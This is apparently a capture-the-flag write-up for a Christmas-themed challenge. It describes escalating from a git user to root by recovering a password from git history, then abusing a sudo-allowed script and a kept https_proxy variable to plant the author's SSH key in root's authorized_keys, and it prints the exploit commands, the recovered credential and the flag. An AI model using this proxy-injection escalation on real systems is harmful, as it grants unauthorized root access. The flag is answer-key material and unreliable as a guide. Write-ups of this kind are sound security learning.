# Cybernissens hjemmeserver (Bonus)

Etter å ha klart å få et fotfeste på Cybernissens hjemmeserver, trenger vi at du finner listen over alle snille og slemme spillere som har spilt. Flagget finner du i `/root/root.txt`.

# Writeup

The previous challenge gave us SSH access as the `git` user. From there we need to escalate our privileges to root in order to read the flag located in `/root/root.txt`. 

I found another repository by the other user on gogs called "gjemt". 
Quickly copied it out and looked at git history.

![alt text](image.png)

Checking out the diff I see that they changed and encrypted the password:

```
diff --git a/passord.txt b/passord.txt
index 688f5d5..8136246 100644
--- a/passord.txt
+++ b/passord.txt
@@ -1 +1 @@
-Cyberlandslagnissen:Rendition2-Ogle-Refrain-Chemist
+VimCrypt~02!�Ԛ
\ No newline at end of file
``` 

It was previously stored in plain text as `Rendition2-Ogle-Refrain-Chemist`. The new one seems to be encrypted with vim's built in encryption.
https://snowscan.io/htb-writeup-kryptos/#
A quick google on `VimCrypt~02` leads to [this stackoverflow post](https://stackoverflow.com/questions/1019555/how-to-decrypt-vim-encrypted-files) which explains how to decrypt it.


```bash
git@d6f0fedb50a8:~/gjemt$ python3
Python 3.12.3 (main, Nov  6 2025, 13:44:16) [GCC 13.3.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> p = open("passord.txt", "rb").read()
>>> p.hex()
'56696d43727970747e303221d5d49a0d661d9837307afc084367d2e0453a1f22e51a90b562301126f01898a87526137ddf1796bc6a260f6ada179fbc63314f6ac60390b76b6e3026e41e98b56149'
>>> 


git@d6f0fedb50a8:~/gjemt$ su - Cyberlandslagnissen
Password: .......

Cyberlandslagnissen@d6f0fedb50a8:~$ sudo -l
Matching Defaults entries for Cyberlandslagnissen on d6f0fedb50a8:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty, env_reset, env_keep+="ftp_proxy http_proxy
    https_proxy no_proxy"

User Cyberlandslagnissen may run the following commands on d6f0fedb50a8:
    (root) NOPASSWD: /usr/local/bin/ghkeys
```

So now we have the password for the user `Cyberlandslagnissen` And we see that it can run `/usr/local/bin/ghkeys` as root without password and it has `env_keep` for `http_proxy` etc.

Looking at the `ghkeys` it seems to be a script which gets SSH keys from github.

```bash
#!/bin/sh 
set -eu 

curl -fsSk "https://github.com/Cyberlandslagnissen.keys" > /root/.ssh/authorized_keys 

chmod 600 /root/.ssh/authorized_keys 
echo "[+] Updated /root/.ssh/authorized_keys from github.com/Cyberlandslagnissen.keys" 
```

Since we can control the `http_proxy` environment variable we can use that to point to a local server we control and serve our own SSH public key to get root access.

So I created a ssh keypair on my local machine and created a simple python script to proxy and serve the file.

When running `sudo https_proxy=http://127.0.0.1:4443 /usr/local/bin/ghkeys` it downloaded my key and I could easily login as root with `ssh root@localhost -i ./id_rsa` and then dump the flag!


# Flag

```
JUL{cH3cK1N9_7H3_N4U9h7Y_4ND_N1c3_l157}
```